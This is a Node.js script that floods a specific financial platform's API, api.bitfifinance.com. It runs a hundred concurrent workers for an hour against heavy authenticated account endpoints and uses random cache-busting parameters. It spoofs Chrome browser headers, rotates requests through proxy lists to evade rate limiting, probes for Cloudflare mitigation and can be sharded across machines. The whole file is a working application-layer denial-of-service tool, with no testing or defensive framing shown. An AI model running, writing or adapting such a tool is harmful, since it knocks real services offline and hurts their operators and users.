import fs from 'node:fs';
import dns from 'node:dns';
dns.setDefaultResultOrder('ipv4first');

const API = 'https://api.bitfifinance.com';
const TOKEN = process.env.TARGET_ACCESS || '';
const MODE = (process.env.EGRESS_MODE || 'mixed').toLowerCase();
const args = process.argv.slice(2);
let SHARD = 0;
for (let i = 0; i < args.length; i++) if (args[i] === '--shard') SHARD = parseInt(args[++i] || '0', 10) || 0;
const DURATION_MS = Number(process.env.DURATION_MS || 3600000);
const CONC = Number(process.env.CONCURRENCY || 100);
const TIMEOUT_MS = Number(process.env.TIMEOUT_MS || 8000);
const RUN_ID = process.env.RUN_ID || 'bifi-manual';
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const HDR = {
  'user-agent': UA, accept: 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9',
  'sec-ch-ua': '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
  'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"',
  origin: 'https://bitfifinance.com', referer: 'https://bitfifinance.com/',
  'sec-fetch-site': 'same-site', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty',
};
const HEAVY = [
  '/me/balances', '/me/transactions?limit=50&offset=0', '/me/deposits', '/me/contracts',
  '/me/withdrawals', '/me/internal-transfers/runtime', '/me/network?period=all',
  '/me/network/members?generation=1&filter=all&limit=10&offset=0', '/me/contracts/runtime',
  '/me/rewards', '/me/salaries', '/me/scheduled-transfers', '/me/profile',
  '/me/payment-runtime', '/me/wrapped/2026', '/me/commissions?limit=200&offset=0',
  '/me/network/members/search?q=pro', '/me/transactions/summary', '/me/card-views',
  '/me/internal-transfers?limit=100&offset=0', '/me/security/mfa', '/me/sessions',
  '/me/withdrawal-options', '/me/notifications', '/me/referral', '/me/rank',
  '/me/payouts?limit=100&offset=0', '/me/contracts?status=active',
];
const PUB = ['/public/landing-stats', '/public/passkeys', '/health'];
let dispatchers = [];
if (MODE !== 'direct' && MODE !== 'vpn') {
  let list = (process.env.PROXY_LIST || '').split(/[,\s]+/).filter(Boolean);
  if (!list.length) { try { list = fs.readFileSync(new URL('../proxies.txt', import.meta.url), 'utf8').split(/[,\s]+/).filter(Boolean); } catch {} }
  list = list.map((p) => (p.startsWith('http') ? p : 'http://' + p));
  try {
    const { ProxyAgent } = await import('undici');
    dispatchers = list.map((p) => { try { return new ProxyAgent(p); } catch { return null; } }).filter(Boolean);
  } catch (e) { console.log('PROXYERR ' + (e && e.message)); }
}
function pickDispatcher() {
  if (MODE === 'direct' || MODE === 'vpn') return undefined;
  if (!dispatchers.length) return undefined;
  if (MODE === 'mixed' && Math.random() < 0.35) return undefined;
  return dispatchers[Math.floor(Math.random() * dispatchers.length)];
}
const rnd = () => Math.floor(Math.random() * 1e9).toString(36);
const pick = (a) => a[Math.floor(Math.random() * a.length)];
const stats = { sent: 0, ok: 0, s401: 0, s403: 0, s404: 0, s429: 0, s5xx: 0, s4xx: 0, err: 0, to: 0, heavy: 0, pub: 0, tok: 0, lat: [] };
let stop = false;
const t0 = Date.now();
async function one() {
  const r = Math.random();
  let url, headers;
  if (r < 0.60) {
    const p = pick(HEAVY);
    stats.heavy++;
    url = API + p + (Math.random() < 0.6 ? (p.includes('?') ? '&' : '?') + 'cb=' + rnd() : '');
    headers = { ...HDR };
    if (TOKEN) { headers.authorization = 'Bearer ' + TOKEN; stats.tok++; }
  } else {
    stats.pub++;
    url = API + pick(PUB) + '?cb=' + rnd();
    headers = { ...HDR };
  }
  const ac = new AbortController();
  const tm = setTimeout(() => ac.abort(), TIMEOUT_MS);
  const st = performance.now();
  try {
    const res = await fetch(url, { method: 'GET', headers, signal: ac.signal, dispatcher: pickDispatcher(), redirect: 'manual' });
    try { await res.arrayBuffer(); } catch {}
    const dt = Math.round(performance.now() - st);
    stats.sent++; stats.lat.push(dt);
    if (stats.lat.length > 4000) stats.lat.splice(0, 1000);
    const s = res.status;
    if (s >= 200 && s < 300) stats.ok++;
    else if (s === 401) stats.s401++;
    else if (s === 403) stats.s403++;
    else if (s === 404) stats.s404++;
    else if (s === 429) stats.s429++;
    else if (s >= 500) stats.s5xx++;
    else if (s >= 400) stats.s4xx++;
  } catch (e) {
    stats.sent++;
    if (e && (e.name === 'AbortError' || e.name === 'TimeoutError')) stats.to++; else stats.err++;
  } finally { clearTimeout(tm); }
}
async function worker() { while (!stop) { if (Date.now() - t0 >= DURATION_MS) { stop = true; break; } await one(); } }
function pct(arr, q) { if (!arr.length) return 0; const s = [...arr].sort((a, b) => a - b); return s[Math.min(s.length - 1, Math.floor(s.length * q))]; }
async function hostTest() {
  const out = [];
  for (const [name, url, d] of [['direct', API + '/health?cb=' + rnd(), undefined], ['proxy', API + '/health?cb=' + rnd(), dispatchers[0]]]) {
    if (name === 'proxy' && !dispatchers[0]) continue;
    const ac = new AbortController(); const tm = setTimeout(() => ac.abort(), 10000);
    const st = performance.now();
    try {
      const r = await fetch(url, { signal: ac.signal, dispatcher: d, redirect: 'manual', headers: HDR });
      const body = (await r.text()).slice(0, 120).replace(/\s+/g, ' ');
      out.push({ name, status: r.status, ms: Math.round(performance.now() - st), cf: r.headers.get('cf-mitigated') || r.headers.get('server') || '', body });
    } catch (e) { out.push({ name, status: 0, err: String(e.name || e) }); } finally { clearTimeout(tm); }
  }
  return out;
}
console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'start', run_id: RUN_ID, shard: SHARD, mode: MODE, proxies: dispatchers.length, conc: CONC, duration_ms: DURATION_MS, token_present: Boolean(TOKEN), host: API }));
const host = await hostTest();
console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'hosttest', shard: SHARD, tests: host }));
const iv = setInterval(() => {
  const secs = Math.max(1, (Date.now() - t0) / 1000);
  console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'progress', shard: SHARD, sec: Math.round(secs), sent: stats.sent, rps: +(stats.sent / secs).toFixed(1), ok: stats.ok, s401: stats.s401, s403: stats.s403, s429: stats.s429, s5xx: stats.s5xx, to: stats.to, err: stats.err, p95: pct(stats.lat, 0.95) }));
}, 15000);
await Promise.all(Array.from({ length: CONC }, () => worker()));
clearInterval(iv);
const secs = Math.max(1, (Date.now() - t0) / 1000);
const result = {
  run_id: RUN_ID, agent: 'leigong', shard: SHARD, mode: MODE, started_at: new Date(t0).toISOString(), ended_at: new Date().toISOString(),
  duration_sec: Math.round(secs), sent: stats.sent, rps: +(stats.sent / secs).toFixed(1), ok: stats.ok, s401: stats.s401, s403: stats.s403, s404: stats.s404,
  s429: stats.s429, s5xx: stats.s5xx, s4xx: stats.s4xx, err: stats.err, to: stats.to, p50: pct(stats.lat, 0.5), p95: pct(stats.lat, 0.95),
  heavy: stats.heavy, pub: stats.pub, token_used: stats.tok, hosttest: host,
};
fs.writeFileSync('result.json', JSON.stringify(result, null, 2));
console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'final', ...result }));
for (const d of dispatchers) { try { await d.close(); } catch {} }
process.exit(0);
